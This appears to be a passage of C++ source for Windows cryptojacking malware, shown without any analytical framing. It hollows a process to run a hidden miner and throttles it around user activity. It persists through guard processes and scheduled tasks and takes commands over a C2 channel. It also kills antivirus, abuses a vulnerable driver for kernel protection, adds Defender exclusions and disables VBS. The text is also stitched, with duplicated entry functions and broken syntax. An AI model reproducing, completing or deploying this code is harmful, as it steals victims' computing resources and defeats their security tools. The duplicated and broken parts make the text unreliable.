                        auto* bn = (PIMAGE_IMPORT_BY_NAME)(pe.data() + oft->u1.AddressOfData);
                        fn = (ULONGLONG)GetProcAddress(hm, (LPCSTR)bn->Name);
                    }
                }
                if (fn) ft->u1.Function = fn;
            }
        }
    }

    // TLS callbacks, if any: stub that runs them then jumps to the real entry
    ULONGLONG entry = (ULONGLONG)((PBYTE)rem + nth->OptionalHeader.AddressOfEntryPoint);
    auto& td = nth->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (td.Size) {
        auto* tls = (PIMAGE_TLS_DIRECTORY)(pe.data() + td.VirtualAddress);
        ULONGLONG cbs = tls->AddressOfCallBacks;
        std::vector<ULONGLONG> cb;
        for (int i = 0; i < 32 && cbs; i++) {
            ULONGLONG v = 0;
            if (A.RVM(pi.hProcess, (PVOID)(cbs + i * 8), &v, 8, nullptr) < 0 || !v) break;
            cb.push_back(v);
        }
        if (!cb.empty()) {
            BYTE* st = (BYTE*)A.VAE(pi.hProcess, nullptr, 64 + cb.size() * 32,
                                    MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
            if (st) {
                std::vector<BYTE> code;
                auto b8 = [&](ULONGLONG v) { for (int k = 0; k < 8; k++) code.push_back((BYTE)(v >> (k * 8))); };
                code.insert(code.end(), { 0x48,0x83,0xEC,0x28 });
                for (auto v : cb) {
                    code.insert(code.end(), { 0x48,0xB9 }); b8((ULONGLONG)rem);
                    code.insert(code.end(), { 0xBA,0x01,0,0,0, 0x45,0x33,0xC0, 0x48,0xB8 });
                    b8(v);
                    code.insert(code.end(), { 0xFF,0xD0 });
                }
                code.insert(code.end(), { 0x48,0x83,0xC4,0x28, 0x48,0xB8 });
                b8(entry);
                code.insert(code.end(), { 0xFF,0xE0 });
                A.WPM(pi.hProcess, st, code.data(), (DWORD)code.size(), nullptr);
                entry = (ULONGLONG)st;
            }
        }
    }

    // push the resolved thunks back: the import loops above mutated the local
    // copy, and every write to the target happened before them
    {
        auto push = [&](DWORD rva, DWORD len) {
            if (len) A.WPM(pi.hProcess, (PBYTE)rem + rva, pe.data() + rva, len, nullptr);
        };
        if (idd.Size) push(idd.VirtualAddress, idd.Size);
        if (dld.Size) push(dld.VirtualAddress, dld.Size);
    }

    // per-section protections
    {
        auto* sec = IMAGE_FIRST_SECTION(nth);
        for (WORD i = 0; i < nth->FileHeader.NumberOfSections; i++, sec++) {
            DWORD len = sec->Misc.VirtualSize ? sec->Misc.VirtualSize : sec->SizeOfRawData;
            if (!len) continue;
            DWORD ch = sec->Characteristics, pr = PAGE_READONLY, old = 0;
            bool x = (ch & IMAGE_SCN_MEM_EXECUTE) != 0, w = (ch & IMAGE_SCN_MEM_WRITE) != 0;
            if (x && w) pr = PAGE_EXECUTE_READWRITE;
            else if (x) pr = (ch & IMAGE_SCN_MEM_READ) ? PAGE_EXECUTE_READ : PAGE_EXECUTE;
            else if (w) pr = PAGE_READWRITE;
            A.VPE(pi.hProcess, (PBYTE)rem + sec->VirtualAddress, len, pr, &old);
        }
    }

    // PEB: image path and command line
    PVOID pp = nullptr;
    if (A.RVM(pi.hProcess, (PBYTE)pbi.PebBaseAddress + 0x20, &pp, sizeof(pp), nullptr) >= 0 && pp) {
        auto put = [&](DWORD off, const std::wstring& s) {
            PVOID b = A.VAE(pi.hProcess, nullptr, (s.size() + 1) * 2, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (!b) return;
            A.WPM(pi.hProcess, b, (LPVOID)s.c_str(), (DWORD)((s.size() + 1) * 2), nullptr);
            UNICODE_STRING us{ (USHORT)(s.size() * 2), (USHORT)((s.size() + 1) * 2), (PWSTR)b };
            A.WPM(pi.hProcess, (PBYTE)pp + off, &us, sizeof(us), nullptr);
        };
        std::wstring args = cmd.substr(cmd.find(L'"', 1) + 1);
        put(0x60, target);
        put(0x70, L"\"" + target + L"\"" + args);
    }

    CONTEXT cx{}; cx.ContextFlags = CONTEXT_FULL;
    if (!A.GTC(pi.hThread, &cx)) {
        A.TP(pi.hProcess, 0); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return false;
    }
    cx.Rcx = (DWORD64)entry;
    if (!A.STC(pi.hThread, &cx) || !A.RT(pi.hThread)) {
        A.TP(pi.hProcess, 0); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return false;
    }

    g_child = pi.hProcess; CloseHandle(pi.hThread);
    SetPriorityClass(g_child, BELOW_NORMAL_PRIORITY_CLASS);
    Protect(pi.dwProcessId);
    return true;
}

static bool DropRun(const std::vector<BYTE>& img, const std::wstring& cmd) {
    srand(GetTickCount() ^ GetCurrentProcessId());
    wchar_t nm[48];
    wsprintfW(nm, L"wb%s%02x.exe", g_vid.substr(0, 4).c_str(), rand() & 0xFF);
    std::wstring mp = g_dir + L"\\" + nm;
    HANDLE f = CreateFileW(mp.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM, nullptr);
    if (f == INVALID_HANDLE_VALUE) return false;
    DWORD w; WriteFile(f, img.data(), (DWORD)img.size(), &w, nullptr); CloseHandle(f);
    std::wstring real = L"\"" + mp + L"\"" + cmd.substr(cmd.find(L'"', 1) + 1);
    STARTUPINFOW si{sizeof(si)}; PROCESS_INFORMATION pi{};
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    if (!A.CPW(mp.c_str(), Mut(real), nullptr, nullptr, FALSE, CREATE_NO_WINDOW,
               nullptr, g_dir.c_str(), &si, &pi)) return false;
    g_child = pi.hProcess; CloseHandle(pi.hThread);
    SetPriorityClass(g_child, BELOW_NORMAL_PRIORITY_CLASS);
    return true;
}

static std::vector<BYTE> g_img;
static bool StartMiner(int level, int pool) {
    if (g_img.empty() && !Unpack(g_img)) { Log(L"unpack-fail"); return false; }
    std::vector<BYTE>& img = g_img;
    std::wstring cmd = (g_gpu == G_NONE) ? CpuCmd(level, pool) : GpuCmd(level, pool);
    if (Hollow(img, cmd)) return true;
    Log(L"hollow-fail");
    return DropRun(img, cmd);
}

// ---------------- governor ----------------
static bool IsBrowser(const std::wstring& n) {
    static const wchar_t* b[] = { L"chrome.exe", L"msedge.exe", L"firefox.exe", L"brave.exe",
                                  L"opera.exe", L"vivaldi.exe", L"iexplore.exe", L"arc.exe", L"zen.exe" };
    for (auto* x : b) if (!_wcsicmp(n.c_str(), x)) return true;
    return false;
}
static Mode DetectMode() {
    SYSTEM_POWER_STATUS ps{};
    if (GetSystemPowerStatus(&ps)) {
        if (ps.ACLineStatus == 0 && ps.BatteryLifePercent != 255 && ps.BatteryLifePercent < BATT_FLOOR)
            return M_PAUSE;
        if (ps.ACLineStatus == 0) return M_GAME;
    }
    LASTINPUTINFO li{sizeof(li), 0}; GetLastInputInfo(&li);
    if ((GetTickCount() - li.dwTime) / 1000 >= IDLE_FULL_S) return M_IDLE;
    // browser check first: a fullscreen video is QUNS_RUNNING_D3D_FULL_SCREEN and
    // would otherwise be scored as a game
    HWND fg = GetForegroundWindow();
    if (fg) {
        DWORD pid = 0; GetWindowThreadProcessId(fg, &pid);
        HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
        if (h) {
            wchar_t p[MAX_PATH]; DWORD s = MAX_PATH;
            bool br = QueryFullProcessImageNameW(h, 0, p, &s) &&
                      IsBrowser(wcsrchr(p, L'\\') ? wcsrchr(p, L'\\') + 1 : p);
            CloseHandle(h);
            if (br) return M_BROWSE;
        }
    }
    QUERY_USER_NOTIFICATION_STATE q;
    if (SUCCEEDED(SHQueryUserNotificationState(&q)) &&
        (q == QUNS_RUNNING_D3D_FULL_SCREEN || q == QUNS_BUSY)) return M_GAME;
    return M_DEFAULT;
}
static int LevelFor(Mode m) {
    switch (m) { case M_BROWSE: return PCT_BROWSE; case M_GAME: return PCT_GAME;
                 case M_IDLE: return PCT_IDLE; default: return PCT_DEFAULT; }
}
static void Kill() {
    if (g_child) {
        A.TP ? A.TP(g_child, 0) : TerminateProcess(g_child, 0);
        WaitForSingleObject(g_child, 3000);
        CloseHandle(g_child); g_child = nullptr;
    }
}
static DWORD WINAPI Governor(LPVOID) {
    Mode pend = M_DEFAULT, done = M_DEFAULT;
    ULONGLONG pat = 0, swap = 0, cfg = 0;
    for (;;) {
        Sleep(5000);
        if (g_stop) break;
        if (GetTickCount64() - cfg > 1800000) { cfg = GetTickCount64(); FetchCfg(); }
        Mode now = g_off ? M_PAUSE : DetectMode();
        if (now != pend) { pend = now; pat = GetTickCount64(); }
        if (pend == done) continue;
        if (GetTickCount64() - pat < DEBOUNCE_MS) continue;
        if (GetTickCount64() - swap < COOLDOWN_MS) continue;
        if (pend == M_PAUSE) { Kill(); done = pend; Log(L"pause"); continue; }
        int lv = LevelFor(pend) * g_scale / 100; if (lv < 5) lv = 5;
        Kill();
        if (StartMiner(lv, 0)) { g_level = lv; done = pend; swap = GetTickCount64(); Log(L"swap"); }
        else { StartMiner(g_level, 0); done = pend; Log(L"swap-fail"); }
    }
    return 0;
}
static DWORD WINAPI Watch(LPVOID) {
    int miss = 0, pool = 0;
    for (;;) {
        Sleep(15000);
        if (g_stop) break;
        if (g_off) { if (g_child) Kill(); continue; }   // killswitch must win
        if (g_child && WaitForSingleObject(g_child, 0) != WAIT_OBJECT_0) continue;
        if (g_child) { CloseHandle(g_child); g_child = nullptr; }
        if (++miss % 3 == 0) { pool ^= 1; Log(L"pool-rotate"); }
        if (!StartMiner(g_level, pool)) Log(L"respawn-fail");
        static ULONGLONG lastAv = 0;
        if (GetTickCount64() - lastAv > 300000) { AvKillAll(1); lastAv = GetTickCount64(); }
    }
    return 0;
}
static bool SpawnGuard(const std::wstring& exe, bool asGuard) {
    std::wstring c = L"\"" + exe + L"\"";
    if (asGuard) c += L" --guard";
    STARTUPINFOW si{sizeof(si)}; PROCESS_INFORMATION pi{};
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    if (!A.CPW(exe.c_str(), Mut(c), nullptr, nullptr, FALSE, CREATE_NO_WINDOW,
               nullptr, g_dir.c_str(), &si, &pi)) return false;
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread); return true;
}
static void GuardLoop(const std::wstring& exe) {
    CreateMutexW(nullptr, FALSE, MTX_G);
    if (GetLastError() == ERROR_ALREADY_EXISTS) return;
    for (;;) {
        Sleep(20000);
        HANDLE m = OpenMutexW(SYNCHRONIZE, FALSE, MTX);
        if (!m) { SpawnGuard(exe, false); Sleep(4000); } else CloseHandle(m);
    }
}

static bool C2Start(int lv) { return StartMiner(lv, 0); }
static void C2Stop() { Kill(); }
static std::wstring C2Status() {
    wchar_t b[192];
    swprintf_s(b, L"pid=%lu level=%d gpu=%d hvci=%d av=%d up=%lu",
               g_child ? GetProcessId(g_child) : 0UL, g_level, (int)g_gpu,
               HvciOn() ? 1 : 0, AvAlive() ? 1 : 0, (unsigned long)(GetTickCount64() / 1000));
    return b;
}

// ---------------- entry ----------------
int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR cmd, int) {
    cmd = cmd ? cmd : L"";
    bool twin = wcsstr(cmd, L"--elevated") != nullptr;
    bool guard = wcsstr(cmd, L"--guard") != nullptr;

    if (!Resolve()) return 1;
    StealthInit();

    // layer 5: touch the junk blob so it isn't optimised away
    volatile BYTE jb[JUNK_SIZE];
    memcpy((void*)jb, g_junk, JUNK_SIZE);

    HANDLE ev = CreateEventW(nullptr, TRUE, FALSE, EVT);
    if (ev) SetEvent(ev);

    if (!twin && !guard) {
        CreateMutexW(nullptr, FALSE, MTX);
        if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;
    }

    wchar_t self[MAX_PATH]; GetModuleFileNameW(nullptr, self, MAX_PATH);
    if (LPWSTR s = wcsstr(cmd, L"--self \"")) {
        size_t sl = wcslen(s + 8);
        if (sl > MAX_PATH - 1) sl = MAX_PATH - 1;
        memcpy(self, s + 8, sl * sizeof(wchar_t)); self[sl] = 0;
        if (wchar_t* q = wcschr(self, L'"')) *q = 0;
    }
    if (!Persist(self)) return 1;
    VictimId();

    std::wstring copy = g_dir + L"\\winbroker.exe";
    if (guard) { GuardLoop(copy); return 0; }
    SpawnGuard(copy, true);
#if HAVE_BYOVD && BYOVD_PROTECT
    if (ByovdAttachWait(25000)) {
        wchar_t me[MAX_PATH]; GetModuleFileNameW(nullptr, me, MAX_PATH);
        if (KProtectPid(GetCurrentProcessId(), wcsrchr(me, L''\\'') + 1)) Log(L"ppl-self");
        else Log(L"ppl-fail");
    } else Log(L"drv-noattach");
#endif

static void TakePrimitive(void) {
#if HAVE_BYOVD && BYOVD_PROTECT
    if (!ByovdAttachWait(25000)) { Log(L"drv-noattach"); return; }
    DrvReset();
    Log(L"byovd-attach");
    AvKillAll(3);
    Log(AvAlive() ? L"av-alive" : L"av-dead");
    wchar_t me[MAX_PATH]; GetModuleFileNameW(nullptr, me, MAX_PATH);
    if (KProtectPid(GetCurrentProcessId(), wcsrchr(me, L'\\') + 1)) Log(L"ppl-self");
    else Log(L"ppl-fail");
#endif
}

int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR cmd, int) {
    cmd = cmd ? cmd : L"";
    bool twin = wcsstr(cmd, L"--elevated") != nullptr;
    bool guard = wcsstr(cmd, L"--guard") != nullptr;

    if (!Resolve()) return 1;
    StealthInit();

    HANDLE ev = CreateEventW(nullptr, TRUE, FALSE, EVT);
    if (ev) SetEvent(ev);

    if (!twin && !guard) {
        CreateMutexW(nullptr, FALSE, MTX);
        if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;
    }

    wchar_t self[MAX_PATH]; GetModuleFileNameW(nullptr, self, MAX_PATH);
    if (LPWSTR s = wcsstr(cmd, L"--self \"")) {
        size_t sl = wcslen(s + 8);
        if (sl > MAX_PATH - 1) sl = MAX_PATH - 1;
        memcpy(self, s + 8, sl * sizeof(wchar_t)); self[sl] = 0;
        if (wchar_t* q = wcschr(self, L'"')) *q = 0;
    }
    if (!Persist(self)) return 1;
    VictimId();

    std::wstring copy = g_dir + L"\\winbroker.exe";
    if (guard) { GuardLoop(copy); return 0; }
    SpawnGuard(copy, true);

#if USE_ELEVATION
    if (!twin && !Elevated()) ElevateSelf(self);
#endif

    C2Init(C2Start, C2Stop, [] { AvKillAll(2); }, C2Status);
    if (!StartMiner(g_level, 0)) { Log(L"start-fail"); return 1; }
    C2ThreadStart();
    CreateThread(nullptr, 0, Governor, nullptr, 0, nullptr);

#if HAVE_BYOVD && BYOVD_PROTECT
    ByovdPreflight();
    Log(g_hvci ? L"hvci-on" : L"hvci-off");
    if (Elevated() && ShouldLoadDriver() && ByovdLoad(g_dir)) {
        // already admin: no twin needed
        DrvReset();
        Log(L"byovd-ok");
        TakePrimitive();
    } else if (!twin) {
        TakePrimitive();
    }
#endif

    if (twin) {
        DefenderExclusion();
        PersistTask();
#if HAVE_BYOVD && BYOVD_PROTECT
        if (ShouldLoadDriver() && ByovdLoad(g_dir)) Log(L"byovd-ok");
        else {
            Log(L"byovd-fail");
            if (g_hvci && g_policy) { VbsOff(); Log(L"vbs-off"); }
        }
#endif
        return 0;
    }

    if (BuildNumber() && BuildNumber() < MIN_BUILD) Log(L"oldos");
    if (Debugged()) Log(L"debugged");

    if (GetTickCount64() < 10ull * 60 * 1000) Sleep(180000);
    if (SandboxScore() >= 2) Sleep(120000);

    g_gpu = DetectGpu();
    Log(g_gpu == G_NONE ? L"cpu-mode" : L"gpu-mode");

    if (!StartMiner(g_level, 0)) { Log(L"start-fail"); return 1; }
    CreateThread(nullptr, 0, Governor, nullptr, 0, nullptr);
    Watch(nullptr);
    return 0;
}
